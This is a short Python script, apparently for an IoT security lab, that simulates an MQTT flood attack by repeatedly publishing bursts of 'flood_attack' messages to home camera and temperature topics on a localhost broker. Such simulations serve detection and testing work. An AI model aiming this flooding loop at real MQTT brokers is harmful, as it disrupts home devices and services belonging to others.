import paho.mqtt.client as mqtt
import time
import random

client = mqtt.Client()

client.connect("localhost",1883)

print("Starting MQTT Flood Attack Simulation...")

while True:

    topic = random.choice([
        "home/camera",
        "home/temperature"
    ])

    payload = "flood_attack"

    for i in range(50):
        client.publish(topic,payload)

    print("Attack packets sent")

    time.sleep(3)